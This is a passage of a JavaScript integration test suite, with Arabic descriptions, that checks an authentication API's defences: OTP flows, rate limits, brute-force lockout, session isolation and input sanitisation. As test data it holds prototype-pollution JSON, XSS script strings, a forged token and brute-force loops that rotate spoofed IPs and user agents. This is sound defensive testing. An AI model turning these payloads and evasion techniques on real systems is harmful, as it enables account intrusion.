        `exact=${weakPwsExact}, statuses=${weakPws.map(r => r.status).join(',')}`);
    
      // 1.24–1.27 Duplicates + Gmail canonicalization (non-Gmail dots preserved)
      const gBase = await registerApiUser(base, { displayName: 'Gmail Base', username: `gbase_${runId}`, email: `alpha.beta.${runId}@gmail.com`, password: 'StrongPassword#123' });
      const gDupExact = await req(base, 'POST', '/api/auth/register-init', { displayName: 'Dup', username: `gbase_${runId}`, email: `alpha.beta.${runId}@gmail.com`, password: 'StrongPassword#123' }, { 'x-live-test-secret': TEST_SECRET });
      const gDupCase = await req(base, 'POST', '/api/auth/register-init', { displayName: 'Dup', username: ` GBASE_${runId} `, email: ` ALPHA.BETA.${runId}@GMAIL.COM `, password: 'StrongPassword#123' }, { 'x-live-test-secret': TEST_SECRET });
      const gDupDot = await req(base, 'POST', '/api/auth/register-init', { displayName: 'Dup', username: `gdot_${runId}`, email: `alphabeta${runId}@gmail.com`, password: 'StrongPassword#123' }, { 'x-live-test-secret': TEST_SECRET });
      const gDupPlus = await req(base, 'POST', '/api/auth/register-init', { displayName: 'Dup', username: `gplus_${runId}`, email: `alpha.beta.${runId}+tag@gmail.com`, password: 'StrongPassword#123' }, { 'x-live-test-secret': TEST_SECRET });
      const gDupAlt = await req(base, 'POST', '/api/auth/register-init', { displayName: 'Dup', username: `galt_${runId}`, email: `alpha.beta.${runId}@googlemail.com`, password: 'StrongPassword#123' }, { 'x-live-test-secret': TEST_SECRET });
      const oDot1 = await registerApiUser(base, { displayName: 'Out1', username: `out1_${runId}`, email: `a.b.${runId}@outlook.com`, password: 'StrongPassword#123' });
      const oDot2 = await registerApiUser(base, { displayName: 'Out2', username: `out2_${runId}`, email: `ab${runId}@outlook.com`, password: 'StrongPassword#123' });
      const gmailCanonBlocked = [gDupDot, gDupPlus, gDupAlt].every(r => r.status === 409 && r.json?.error === 'EMAIL_EXISTS');
      record('1.24-1.27', 1,
        gBase.status === 201 && [gDupExact, gDupCase].every(r => r.status === 409) && gmailCanonBlocked &&
        oDot1.status === 201 && oDot2.status === 201,
        'منع التكرار وتوحيد Gmail فقط (Dot/+tag/googlemail) دون النطاقات الأخرى',
        `dups=${[gDupExact, gDupCase, gDupDot, gDupPlus, gDupAlt].map(r => `${r.status}/${r.json?.error || ''}`).join(',')}, outlook=${oDot1.status}/${oDot2.status}`);
    
      // 1.28 Concurrent registration race
      const raceEmail = `race_${runId}@gmail.com`;
      const raceUser = `race_${runId}`;
      const raceRes = await Promise.all([1, 2, 3, 4].map(() =>
        req(base, 'POST', '/api/auth/register-init', { displayName: 'Race User', username: raceUser, email: raceEmail, password: 'StrongPassword#123' }, { 'x-live-test-secret': TEST_SECRET })
      ));
      record('1.28', 1, raceRes.filter(r => r.status === 200).length === 1 && raceRes.filter(r => r.status === 409 || r.status === 429).length === 3,
        'حماية سباق التسجيل المتزامن (4 طلبات متوازية -> 1 نجاح و3 تعارض أو تبريد)',
        raceRes.map(r => r.status).join(','));
    
      // 1.34 / 1.35 / 1.37 / 1.41 / 1.54 / 1.58 OTP registration flow (register-init / register-verify / register-resend-otp)
      const regNoBot = await req(base, 'POST', '/api/auth/register-init', {
        displayName: 'No Bot', username: `nbot_${runId}`, email: `nbot_${runId}@gmail.com`, password: 'StrongPassword#123'
      });
      const regInitOk = await req(base, 'POST', '/api/auth/register-init', {
        displayName: 'OTP User', username: `otpreg_${runId}`, email: `otp.reg.${runId}@gmail.com`, password: 'StrongPassword#123'
      }, { 'x-live-test-secret': TEST_SECRET });
      const regVerifyCode = regInitOk.json?.devPreviewCode || '';
      const regVerifyHp = await req(base, 'POST', '/api/auth/register-verify', { email: `otp.reg.${runId}@gmail.com`, otpCode: '000000', fax_number: 'bot' });
      const regVerifyOk = await req(base, 'POST', '/api/auth/register-verify', {
        email: `otpreg${runId}+alias@googlemail.com`,
        otpCode: `\u200B${toArabicDigits(regVerifyCode.slice(0, 3))}-${toPersianDigits(regVerifyCode.slice(3))}`
      });
      const regVerifyReplay = await req(base, 'POST', '/api/auth/register-verify', { email: `otp.reg.${runId}@gmail.com`, otpCode: regVerifyCode });
      record('1.34-1.35/1.41/8.22', 1,
        regNoBot.status === 403 && regNoBot.json?.isBot === true && regInitOk.status === 200 && regVerifyCode.length === 6 &&
        regVerifyHp.status === 403 && regVerifyHp.json?.isBot === true && regVerifyOk.status === 201 && regVerifyOk.json?.user?.isEmailVerified === true &&
        regVerifyReplay.status === 400 && regVerifyReplay.json?.otpMissing === true,
        'تدفق register-init -> register-verify (رمز بشري، honeypot، أرقام عربية/فارسية، منع Replay)',
        `noBot=${regNoBot.status}/${regNoBot.json?.isBot}, init=${regInitOk.status}, hp=${regVerifyHp.status}/${regVerifyHp.json?.isBot}, verify=${regVerifyOk.status}/${regVerifyOk.json?.user?.isEmailVerified}, replay=${regVerifyReplay.status}`);
    
      // 1.37 Exhaust 5 wrong OTPs on register-verify
      const regExInit = await req(base, 'POST', '/api/auth/register-init', {
        displayName: 'Exhaust OTP', username: `exreg_${runId}`, email: `exreg_${runId}@gmail.com`, password: 'StrongPassword#123'
      }, { 'x-live-test-secret': TEST_SECRET });
      const exRes = [];
      for (let i = 0; i < 5; i++) {
        exRes.push(await req(base, 'POST', '/api/auth/register-verify', { email: `exreg_${runId}@gmail.com`, otpCode: '000000' }));
      }
      const exRealAfterExhaust = await req(base, 'POST', '/api/auth/register-verify', { email: `exreg_${runId}@gmail.com`, otpCode: regExInit.json?.devPreviewCode });
      const exResendHp = await req(base, 'POST', '/api/auth/register-resend-otp', { email: `exreg_${runId}@gmail.com`, hp_website: 'spam' });
      record('1.37/1.58', 1,
        regExInit.status === 200 && exRes.slice(0, 4).every(r => r.status === 401 && r.json?.invalidOtp === true) && exRes[4].status === 400 && exRes[4].json?.otpExhausted === true &&
        exRealAfterExhaust.status === 400 && exRealAfterExhaust.json?.otpMissing === true &&
        exResendHp.status === 403 && exResendHp.json?.isBot === true,
        'استنفاد رمز التسجيل بعد 5 محاولات خاطئة (otpExhausted) ورفض الرمز الحقيقي بعدها ومصيدة register-resend-otp',
        `1..4=${exRes.slice(0, 4).map(r => `${r.status}/${r.json?.invalidOtp}`).join(',')}, 5th=${exRes[4].status}/${exRes[4].json?.otpExhausted}, after=${exRealAfterExhaust.status}/${exRealAfterExhaust.json?.otpMissing}, resendHp=${exResendHp.status}`);
    
      // 1.54 Race collision right before register-verify activation
      const raceOtpInit = await req(base, 'POST', '/api/auth/register-init', {
        displayName: 'Race OTP', username: `raceotp_${runId}`, email: `raceotp_${runId}@gmail.com`, password: 'StrongPassword#123'
      }, { 'x-live-test-secret': TEST_SECRET });
      await registerApiUser(base, { displayName: 'Stealer', username: `raceotp_${runId}`, email: `steal_${runId}@gmail.com`, password: 'StrongPassword#123' });
      const raceOtpVerify = await req(base, 'POST', '/api/auth/register-verify', { email: `raceotp_${runId}@gmail.com`, otpCode: raceOtpInit.json?.devPreviewCode });
      record('1.54', 1, raceOtpVerify.status === 409 && raceOtpVerify.json?.error === 'USERNAME_EXISTS',
        'إعادة فحص تصادم اسم المستخدم لحظة تأكيد OTP لمنع سباق التسجيل', `HTTP ${raceOtpVerify.status} ${raceOtpVerify.json?.error}`);
    
      // 1.53 / 1.55 / 1.47 / 1.66 Email verification OTP (confirm before send, honeypot, cross-target, cooldown, fullwidth, alreadyVerified, SMTP fault sim)
      const vUser = await registerApiUser(base, { displayName: 'Verify Me', username: `ver_${runId}`, email: `ver_${runId}@gmail.com`, password: 'StrongPassword#123' });
      const vBeforeSend = await req(base, 'POST', '/api/auth/email/confirm-verify-otp', { otpCode: '123456' }, { Cookie: vUser.cookie });
      const vHp1 = await req(base, 'POST', '/api/auth/email/send-verify-otp', { fax_number: 'bot' }, { Cookie: vUser.cookie });
      const vHp2 = await req(base, 'POST', '/api/auth/email/confirm-verify-otp', { otpCode: '', company_fax_number: 'bot' }, { Cookie: vUser.cookie });
      const vCross = await req(base, 'POST', '/api/auth/email/send-verify-otp', { userId: gBase.user.id }, { Cookie: vUser.cookie });
      const vUnauthSim = await req(base, 'POST', '/api/auth/email/send-verify-otp', {}, { Cookie: vUser.cookie, 'x-simulate-smtp-timeout': 'true' });
      const vCooldown = await req(base, 'POST', '/api/auth/email/send-verify-otp', {}, { Cookie: vUser.cookie });
      const vConfirm = await req(base, 'POST', '/api/auth/email/confirm-verify-otp', { otpCode: toFullwidthDigits(vUnauthSim.json?.devPreviewCode) }, { Cookie: vUser.cookie });
      record('1.47/1.53/1.55/1.61/8.22', 1,
        vBeforeSend.status === 400 && vBeforeSend.json?.otpMissing === true &&
        vHp1.status === 403 && vHp1.json?.isBot === true && vHp2.status === 403 && vHp2.json?.isBot === true && vCross.status === 403 && !vCross.json?.isBot &&
        vUnauthSim.status === 200 && vCooldown.status === 429 && vCooldown.json?.reason === 'COOLDOWN' &&
        vConfirm.status === 200 && vConfirm.json?.user?.isEmailVerified === true,
        'توثيق البريد عبر OTP (otpMissing قبل الإرسال، honeypot، منع استهداف الغير، تجاهل محاكاة SMTP غير المصرحة، مهلة الانتظار، وأرقام عريضة)',
        `pre=${vBeforeSend.status}, hp=${vHp1.status}/${vHp1.json?.isBot}:${vHp2.status}/${vHp2.json?.isBot}, cross=${vCross.status}/bot=${Boolean(vCross.json?.isBot)}, unauthSim=${vUnauthSim.status}, cd=${vCooldown.status}, ok=${vConfirm.status}`);
    
      // 5.21 / 5.33 / 8.23 Authorized SMTP fault simulation (504 timeout & 502 failure)
      const smtpU1 = await registerApiUser(base, { displayName: 'Smtp1', username: `smtp1_${runId}`, email: `smtp1_${runId}@gmail.com`, password: 'StrongPassword#123' });
      const smtpU2 = await registerApiUser(base, { displayName: 'Smtp2', username: `smtp2_${runId}`, email: `smtp2_${runId}@gmail.com`, password: 'StrongPassword#123' });
      const smtp504 = await req(base, 'POST', '/api/auth/email/send-verify-otp', {}, { Cookie: smtpU1.cookie, 'x-live-test-secret': TEST_SECRET, 'x-simulate-smtp-timeout': 'true' });
      const smtp502 = await req(base, 'POST', '/api/auth/email/send-verify-otp', {}, { Cookie: smtpU2.cookie, 'x-live-test-secret': TEST_SECRET, 'x-simulate-smtp-failure': 'true' });
      record('5.21/5.33/8.23', 5,
        smtp504.status === 504 && smtp504.json?.smtpError === true && smtp504.json?.timeout === true &&
        smtp502.status === 502 && smtp502.json?.smtpError === true && smtp502.json?.timeout === false,
        'تصنيف أخطاء SMTP ومهلة الاتصال الموحّد (504 timeout و502 failure مع علم smtpError)',
        `504=${smtp504.status}/${smtp504.json?.timeout}, 502=${smtp502.status}/${smtp502.json?.timeout}`);
    
      // 1.40 register-resend-otp missing pending + 20/15m IP rate limit
      const rsMissing = await req(base, 'POST', '/api/auth/register-resend-otp', { email: `nopend_${runId}@gmail.com` });
      const rsIp = { 'X-Forwarded-For': '198.51.100.140' };
      const rsResponses = [];
      for (let i = 0; i < 21; i++) {
        rsResponses.push(await req(base, 'POST', '/api/auth/register-resend-otp', { email: `nopend_${i}_${runId}@gmail.com` }, rsIp));
      }
      record('1.40-ip', 1,
        rsMissing.status === 400 && rsMissing.json?.otpMissing === true &&
        rsResponses.slice(0, 20).every(r => r.status === 400 && r.json?.otpMissing === true) &&
        rsResponses[20].status === 429 && rsResponses[20].json?.rateLimitExceeded === true,
        'حماية register-resend-otp (رفض الطلب غير الموجود otpMissing وحد 20 طلب/15 دقيقة لكل IP)',
        `missing=${rsMissing.status}, first20=${rsResponses.slice(0, 20).every(r => r.status === 400 && r.json?.otpMissing === true)}, 21st=${rsResponses[20].status}/${rsResponses[20].json?.rateLimitExceeded}`);
    
      // 1.59 Concurrent register-init with Gmail dot/+tag aliases & 1.62 email collision right before register-verify
      const riConc = await Promise.all([
        req(base, 'POST', '/api/auth/register-init', { displayName: 'Conc1', username: `conc1_${runId}`, email: `conc.reg.${runId}@gmail.com`, password: 'StrongPassword#123' }, { 'x-live-test-secret': TEST_SECRET }),
        req(base, 'POST', '/api/auth/register-init', { displayName: 'Conc2', username: `conc2_${runId}`, email: `concreg${runId}+alias@googlemail.com`, password: 'StrongPassword#123' }, { 'x-live-test-secret': TEST_SECRET })
      ]);
      const emColInit = await req(base, 'POST', '/api/auth/register-init', { displayName: 'EmCol', username: `emcol_${runId}`, email: `emcol_${runId}@gmail.com`, password: 'StrongPassword#123' }, { 'x-live-test-secret': TEST_SECRET });
      await registerApiUser(base, { displayName: 'EmSteal', username: `emsteal_${runId}`, email: `emcol_${runId}@gmail.com`, password: 'StrongPassword#123' });
      const emColVerify = await req(base, 'POST', '/api/auth/register-verify', { email: `emcol_${runId}@gmail.com`, otpCode: emColInit.json?.devPreviewCode });
      record('1.59/1.62', 1,
        riConc.filter(r => r.status === 200).length === 1 &&
        riConc.every(r => r.status === 200 || r.status === 409 || r.status === 429) &&
        emColVerify.status === 409 && emColVerify.json?.error === 'EMAIL_EXISTS',
        'أقفال التزامن لـ register-init بمرادفات Gmail وإعادة فحص تصادم البريد لحظة register-verify',
        `initConc=${riConc.map(r => r.status).join(',')}, emailCol=${emColVerify.status}/${emColVerify.json?.error}`);
    
      // 1.7 / 1.8 / 1.56 / 1.57 Handshake IP limit (3/min), availability quota (25/hs dev), anon 12/10m IP limit, and bot quarantine
      const hsIp = { 'X-Forwarded-For': '198.51.100.10' };
      const hQuota = await req(base, 'POST', '/api/auth/handshake', {}, hsIp);
      const hQuotaTok = hQuota.json?.handshakeToken || '';
      const availChecks = [];
      for (let i = 0; i < 26; i++) {
        availChecks.push(await req(base, 'GET', `/api/auth/check-availability?username=q_${i}_${runId}`, undefined, {
          'x-handshake-token': hQuotaTok,
          Cookie: gBase.cookie,
          ...hsIp
        }));
      }
      const hs2 = await req(base, 'POST', '/api/auth/handshake', {}, hsIp);
      const hs3 = await req(base, 'POST', '/api/auth/handshake', {}, hsIp);
      const hs4 = await req(base, 'POST', '/api/auth/handshake', {}, hsIp);
      // 1.56 Anon 12/10m IP limit
      const anonIp = { 'X-Forwarded-For': '198.51.100.11' };
      const anonHs = await req(base, 'POST', '/api/auth/handshake', {}, anonIp);
      const anonTok = anonHs.json?.handshakeToken || '';
      const anonChecks = [];
      for (let i = 0; i < 13; i++) {
        anonChecks.push(await req(base, 'GET', `/api/auth/check-availability?username=an_${i}_${runId}`, undefined, { 'x-handshake-token': anonTok, ...anonIp }));
      }
      // 1.56 Bot quarantine after >10 bot strikes (strikes 1..11 are non-quarantined 403; request 12 is quarantined 403 & blocks handshake)
      const qIp = { 'X-Forwarded-For': '198.51.100.12' };
      const qAttempts = [];
      for (let i = 0; i < 12; i++) {
        qAttempts.push(await req(base, 'GET', `/api/auth/check-availability?username=bot_${i}`, undefined, qIp));
      }
      const qExactBoundary =
        qAttempts.slice(0, 11).every(r => r.status === 403 && r.json?.isBot === true && !r.json?.quarantined) &&
        qAttempts[11].status === 403 && qAttempts[11].json?.quarantined === true;
      const qHsBlocked = await req(base, 'POST', '/api/auth/handshake', {}, qIp);
      record('1.7/1.8-dev/1.56/1.57', 1,
        availChecks.slice(0, 25).every(r => r.status === 200) && availChecks[25].status === 403 && availChecks[25].json?.quotaExceeded === true &&
        hs2.status === 200 && hs3.status === 200 && hs4.status === 429 && hs4.json?.rateLimitExceeded === true &&
        anonChecks.slice(0, 12).every(r => r.status === 200) && anonChecks[12].status === 429 && anonChecks[12].json?.requiresCaptcha === true &&
        qExactBoundary && qHsBlocked.status === 403 && qHsBlocked.json?.quarantined === true,
        'كوتا التوفر (25/تصريح، 12/10د غير مصادق)، حد Handshake (3/د)، والحجر الصحي بعد تجاوز 10 مخالفات بوت (المخالفة 11 تُفعّل الحجر والطلب 12 يُحظر مع منع handshake بعدها)',
        `1..25/26=${availChecks.slice(0, 25).every(r => r.status === 200)}/${availChecks[25].status}, hs4=${hs4.status}, anon1..12/13=${anonChecks.slice(0, 12).every(r => r.status === 200)}/${anonChecks[12].status}, qExact=${qExactBoundary}/q12=${qAttempts[11].json?.quarantined}/hs=${qHsBlocked.status}`);
    
      // =========================================================================
      // SECTION 2: Login, Brute-Force, Sessions, Cookies, CSRF, Sanitization, Profile
      // =========================================================================
      const specialPw = '  Sp3c!al P@ss #2026  ';
      const spUser = await registerApiUser(base, { displayName: `Special ${runId}`, username: `sp_${runId}`, email: `sp.user.${runId}@gmail.com`, password: specialPw });
      const lByUser = await req(base, 'POST', '/api/auth/login', { identifier: spUser.user.username, password: specialPw });
      const lByAt = await req(base, 'POST', '/api/auth/login', { identifier: `@${spUser.user.username}`, password: specialPw });
      const lByEmail = await req(base, 'POST', '/api/auth/login', { identifier: spUser.user.email, password: specialPw });
      const lByDot = await req(base, 'POST', '/api/auth/login', { identifier: `spuser${runId}+x@googlemail.com`, password: specialPw });
      const lTrimFail = await req(base, 'POST', '/api/auth/login', { identifier: spUser.user.username, password: specialPw.trim() });
      const lCaseFail = await req(base, 'POST', '/api/auth/login', { identifier: spUser.user.username, password: specialPw.toLowerCase() });
      const lDisplayFail = await req(base, 'POST', '/api/auth/login', { identifier: spUser.user.displayName, password: specialPw });
      record('2.1-2.5/2.54', 2,
        [lByUser, lByAt, lByEmail, lByDot].every(r => r.status === 200) &&
        lTrimFail.status === 401 && lCaseFail.status === 401 && lDisplayFail.status === 401,
        'الدخول باليوزر/@/البريد/مرادفات Gmail وحساسية الحالة والمسافات الطرفية ورفض الاسم الظاهر',
        `ok=${[lByUser, lByAt, lByEmail, lByDot].map(r => r.status).join(',')}, fail=${lTrimFail.status}/${lCaseFail.status}/${lDisplayFail.status}`);
    
      // 2.14 All 5 honeypot fields on login
      const hpFields = ['fax_number', 'company_fax_number', 'hp_website', 'security_check_url', 'user_fax_code'];
      const hpLoginRes = await Promise.all(hpFields.map(f =>
        req(base, 'POST', '/api/auth/login', { identifier: spUser.user.username, password: specialPw, [f]: 'bot' })
      ));
      record('2.14/6.10', 2, hpLoginRes.every(r => r.status === 403 && r.json?.isBot === true),
        'حظر مصائد Honeypot الخمس في مسار تسجيل الدخول', hpLoginRes.map(r => r.status).join(','));
    
      // 2.9 / 2.10 / 2.11 Brute-force backoff, global lock across IPs, victim lock NOT cleared by attacker login
      const bfUser = await registerApiUser(base, { displayName: `Victim ${runId}`, username: `bf_${runId}`, email: `bf_${runId}@gmail.com`, password: 'StrongPassword#123' });
      const atkUser = await registerApiUser(base, { displayName: `Attacker ${runId}`, username: `atk_${runId}`, email: `atk_${runId}@gmail.com`, password: 'StrongPassword#123' });
      const bfResults = [];
      for (let i = 1; i <= 5; i++) {
        bfResults.push(await req(base, 'POST', '/api/auth/login', { identifier: bfUser.user.username, password: `WrongPass#${i}` }, {
          'X-Forwarded-For': `203.0.113.${i}`,
          'x-device-id': `dev_rot_${i}`,
          'User-Agent': `RotatingUA/${i}.0`
        }));
      }
      const atkOk = await req(base, 'POST', '/api/auth/login', { identifier: atkUser.user.username, password: 'StrongPassword#123' }, { 'X-Forwarded-For': '203.0.113.5' });
      const victimStillLocked = await req(base, 'POST', '/api/auth/login', { identifier: bfUser.user.username, password: 'StrongPassword#123' }, { 'X-Forwarded-For': '203.0.113.99' });
      record('2.9-2.11', 2,
        bfResults[1].json?.requiresCaptcha === true && bfResults[1].json?.backoffSeconds >= 1 &&
        bfResults[2].json?.backoffSeconds > bfResults[1].json?.backoffSeconds &&
        bfResults[3].json?.backoffSeconds > bfResults[2].json?.backoffSeconds &&
        bfResults[4].status === 429 && bfResults[4].json?.locked === true && Number(bfResults[4].res.headers.get('retry-after')) >= 15 &&
        atkOk.status === 200 && victimStillLocked.status === 429 && victimStillLocked.json?.locked === true,
        'التأخير التصاعدي والقفل العالمي عبر IPs متغيرة وعدم تصفير قفل الضحية بدخول المهاجم',
        `2nd=${bfResults[1].json?.requiresCaptcha}/${bfResults[1].json?.backoffSeconds}s, 3rd=${bfResults[2].json?.backoffSeconds}s, 4th=${bfResults[3].json?.backoffSeconds}s, 5th=${bfResults[4].status}, atk=${atkOk.status}, victim=${victimStillLocked.status}`);
    
      // 2.35 Unknown username triggers same progressive backoff & lockout (anti-enumeration)
      const ghostUser = `ghost_none_${runId}`;
      const ghostRes = [];
      for (let i = 1; i <= 5; i++) {
        ghostRes.push(await req(base, 'POST', '/api/auth/login', { identifier: ghostUser, password: `GuessPass#${i}` }, { 'X-Forwarded-For': `203.0.114.${i}` }));
      }
      record('2.35', 2,
        ghostRes[0].status === 401 && ghostRes[1].json?.requiresCaptcha === true && ghostRes[1].json?.backoffSeconds >= 1 &&
        ghostRes[2].json?.backoffSeconds > ghostRes[1].json?.backoffSeconds &&
        ghostRes[3].json?.backoffSeconds > ghostRes[2].json?.backoffSeconds &&
        ghostRes[4].status === 429 && ghostRes[4].json?.locked === true,
        'تطبيق نفس التأخير التصاعدي والقفل على أسماء المستخدمين غير المسجلة لمنع التخمين والتعداد',
        `1st=${ghostRes[0].status}, 2nd=${ghostRes[1].json?.requiresCaptcha}/${ghostRes[1].json?.backoffSeconds}s, 3rd=${ghostRes[2].json?.backoffSeconds}s, 4th=${ghostRes[3].json?.backoffSeconds}s, 5th=${ghostRes[4].status}`);
    
      // 2.16 / 2.17 / 2.18 / 2.44 Prefix isolation, /api/auth/me isolation, secret stripping, validate-session
      const prefA = await registerApiUser(base, { displayName: 'Ali', username: `ali_${runId}`, email: `ali_${runId}@gmail.com`, password: 'StrongPassword#123' });
      const prefB = await registerApiUser(base, { displayName: 'Ali Work', username: `ali_${runId}_work`, email: `ali_work_${runId}@gmail.com`, password: 'StrongPassword#123' });
      const meCross = await req(base, 'GET', `/api/auth/me?userId=${encodeURIComponent(prefB.user.id)}`, undefined, { Cookie: prefA.cookie });
      const meCrossHdr = await req(base, 'GET', '/api/auth/me', undefined, { Cookie: prefA.cookie, 'x-user-id': prefB.user.id });
      const mePrefixLong = await req(base, 'GET', `/api/auth/me?userId=${encodeURIComponent(prefA.user.id + '_work')}`, undefined, { Cookie: prefA.cookie });
      const mePrefixShort = await req(base, 'GET', `/api/auth/me?userId=${encodeURIComponent(prefA.user.id.slice(0, -1))}`, undefined, { Cookie: prefA.cookie });
      const mePrefixUname = await req(base, 'GET', '/api/auth/me', undefined, { Cookie: prefA.cookie, 'x-user-id': prefB.user.username });
      const prefARawTok = String(prefA.cookie || '').replace(/^sc_session=/, '');
      const meTokPrefix = await req(base, 'GET', '/api/auth/me', undefined, { Authorization: `Bearer ${prefARawTok.slice(0, -2)}` });
      const meBadTok = await req(base, 'GET', '/api/auth/me', undefined, { Authorization: 'Bearer sc_tok_forged.deadbeef' });
      const meOk = await req(base, 'GET', '/api/auth/me', undefined, { Cookie: prefA.cookie });
      const secretKeys = ['password', 'passwordHash', 'passwordHistory', 'twoFactorSecret', 'pendingTwoFactorSecret', 'twoFactorBackupCodes', 'pinCode', 'pinHash', 'patternPath', 'patternHash', 'webauthnPublicKey'];
      const exposesSecret = secretKeys.some(k => k in (meOk.json?.user || {}));
      record('2.16-2.18/2.44', 2,
        meCross.status === 403 && meCrossHdr.status === 403 &&
        mePrefixLong.status === 403 && mePrefixShort.status === 403 && mePrefixUname.status === 403 &&
        meTokPrefix.status === 401 && meBadTok.status === 401 &&
        meOk.status === 200 && meOk.json?.user?.id === prefA.user.id && !exposesSecret,
        'عزل /api/auth/me ومنع تصادم البادئات (ID/username/token) ورفض التوكن المزور وحجب جميع الحقول السرية',
        `cross=${meCross.status}/${meCrossHdr.status}, pref=${mePrefixLong.status}/${mePrefixShort.status}/${mePrefixUname.status}, tokPref=${meTokPrefix.status}, bad=${meBadTok.status}, ok=${meOk.status}, secretLeak=${exposesSecret}`);
    
      // 2.20 Cookie attributes on HTTP vs HTTPS (via x-forwarded-proto)
      const httpSetCookie = getAllSetCookies(lByUser.res).find(c => c.startsWith('sc_session=')) || '';
      const httpsLogin = await req(base, 'POST', '/api/auth/login', { identifier: prefA.user.username, password: 'StrongPassword#123' }, { 'X-Forwarded-Proto': 'https' });
      const httpsSetCookie = getAllSetCookies(httpsLogin.res).find(c => c.startsWith('sc_session=')) || '';
      record('2.20/2.48', 2,
        httpSetCookie.includes('HttpOnly') && httpSetCookie.includes('Path=/') && httpSetCookie.includes('SameSite=Lax') && httpSetCookie.includes('Max-Age=2592000') &&
        !httpSetCookie.includes('Secure') && !httpSetCookie.includes('Partitioned') &&
        httpsSetCookie.includes('HttpOnly') && httpsSetCookie.includes('Path=/') && httpsSetCookie.includes('Max-Age=2592000') &&
        httpsSetCookie.includes('SameSite=None') && httpsSetCookie.includes('Secure') && httpsSetCookie.includes('Partitioned'),
        'خصائص كوكي sc_session (HttpOnly، Path=/، Max-Age=30d، Lax بلا Secure/Partitioned على HTTP، None/Secure/Partitioned على HTTPS)',
        `http=${httpSetCookie.includes('HttpOnly')}/${httpSetCookie.includes('Path=/')}/${httpSetCookie.includes('SameSite=Lax')}/${httpSetCookie.includes('Max-Age=2592000')}/noSec=${!httpSetCookie.includes('Secure')}/noPart=${!httpSetCookie.includes('Partitioned')}, https=${httpsSetCookie.includes('HttpOnly')}/${httpsSetCookie.includes('Path=/')}/${httpsSetCookie.includes('SameSite=None')}/${httpsSetCookie.includes('Secure')}/${httpsSetCookie.includes('Partitioned')}`);
    
      // 2.22 Concurrent 20-session cap & sanitized /api/auth/sessions
      const sessUser = await registerApiUser(base, { displayName: 'Sess User', username: `sess_${runId}`, email: `sess_${runId}@gmail.com`, password: 'StrongPassword#123' });
      for (let i = 0; i < 22; i++) {
        await req(base, 'POST', '/api/auth/login', { identifier: sessUser.user.username, password: 'StrongPassword#123' }, { 'x-device-id': `dev_${i}` });
      }
      const lastLogin = await req(base, 'POST', '/api/auth/login', { identifier: sessUser.user.username, password: 'StrongPassword#123' }, { 'x-device-id': 'dev_final' });
      const lastCookie = extractCookie(lastLogin.res, 'sc_session');
      const sessionsList = await req(base, 'GET', '/api/auth/sessions', undefined, { Cookie: lastCookie });
      const hasSecretSession = (sessionsList.json?.sessions || []).some(s => 'token' in s || 'tokenHash' in s);
      const oldSessCheck = await req(base, 'GET', '/api/auth/me', undefined, { Cookie: sessUser.cookie });
      record('2.22/2.44/2.49', 2,
        sessionsList.status === 200 && (sessionsList.json?.sessions || []).length === 20 && !hasSecretSession && oldSessCheck.status === 401,
        'سقف الـ 20 جلسة متزامنة (إسقاط الأقدم) وإخفاء token/tokenHash في /api/auth/sessions',
        `count=${sessionsList.json?.sessions?.length}, secretLeak=${hasSecretSession}, oldest=${oldSessCheck.status}`);
    
      // 2.25 Deleted sync-credentials route returns 404
      const syncCred = await req(base, 'POST', '/api/auth/sync-credentials', {});
      record('2.25', 2, syncCred.status === 404,
        'تأكيد إزالة مسار /api/auth/sync-credentials (404)', `HTTP ${syncCred.status}`);
    
      // 2.28 Prototype pollution stripped (raw JSON wire payload!)
      const ppRaw = JSON.stringify({ displayName: 'Clean Name' }).slice(0, -1) + ',"__proto__":{"polluted":true},"constructor":{"prototype":{"polluted":true}}}';
      const ppRes = await reqRaw(base, 'POST', '/api/auth/update-profile', ppRaw, { Cookie: prefA.cookie });
      record('2.28', 2, ppRes.status === 200 && ppRes.json?.user?.displayName === 'Clean Name' && !({}).polluted,
        'منع تلويث النماذج الأولية (__proto__/constructor/prototype) عند تحديث الملف الشخصي',
        `HTTP ${ppRes.status}, dn=${ppRes.json?.user?.displayName}, polluted=${Boolean(({}).polluted)}`);
    
      // 2.28-all28 All 28 LITERAL_SECRET_FIELDS with XSS/special chars preserved verbatim while normal fields sanitized
      const literalPwd = 'A<script>1</script>onclick="x"&#\\;Z9';
      const litUser = await registerApiUser(base, {
        displayName: 'Safe<script>alert(1)</script>Name',
        username: `lit28_${runId}`,
        email: `lit28_${runId}@gmail.com`,
        password: literalPwd
      });
      const all28Fields = [
        'password', 'oldPassword', 'newPassword', 'confirmPassword', 'currentPassword',
        'passwordHash', 'pinCode', 'pin', 'patternPath', 'token', 'stepUpToken',
        'botToken', 'handshakeToken', 'refreshToken', 'signature', 'secret',
        'twoFactorSecret', 'pendingTwoFactorSecret', 'totpCode', 'cookie', 'hash',
        'credentialId', 'biometricCredentialId', 'webauthnCredentialId', 'publicKey',
        'publicKeySpki', 'webauthnPublicKey', 'challenge'
      ];
      const all28Payload = { identifier: litUser.user.username };
      for (const k of all28Fields) all28Payload[k] = literalPwd;
      const all28Raw = JSON.stringify(all28Payload).slice(0, -1) + ',"__proto__":{"polluted28":true},"constructor":{"prototype":{"polluted28":true}}}';
      const litLoginOk = await reqRaw(base, 'POST', '/api/auth/login', all28Raw);
      const litLoginSanitized = await req(base, 'POST', '/api/auth/login', { identifier: litUser.user.username, password: 'Aonclick="x"&#\\;Z9' });
      const literalPwd2 = 'B<script>2</script>onerror="y"&#\\;Q8';
      const litChgPw = await req(base, 'POST', '/api/auth/change-password', {
        oldPassword: literalPwd,
        newPassword: literalPwd2,
        confirmPassword: literalPwd2
      }, { Cookie: extractCookie(litLoginOk.res, 'sc_session') || litUser.cookie });
      const litCookie2 = extractCookie(litChgPw.res, 'sc_session') || litUser.cookie;
      const litProfUn = await req(base, 'POST', '/api/auth/update-profile', {
        username: `lit28b_${runId}`,
        currentPassword: literalPwd2
      }, { Cookie: litCookie2 });
      record('2.28-all28', 2,
        litUser.status === 201 && !String(litUser.user?.displayName || '').includes('<script>') &&
        litLoginOk.status === 200 && litLoginSanitized.status === 401 &&
        litChgPw.status === 200 && litProfUn.status === 200 && !({}).polluted28,
        'تمرير حقول كلمات السر الـ 5 حرفياً عبر المسارات الفعلية مع رموز XSS (وتضمين بقية الـ 28 في الطلب) وتطهير الحقول العادية ومنع تلويث prototype',
        `reg=${litUser.status}, dnClean=${!String(litUser.user?.displayName || '').includes('<script>')}, exactLogin=${litLoginOk.status}, strippedLogin=${litLoginSanitized.status}, chgPw=${litChgPw.status}, profCurPw=${litProfUn.status}`);
    
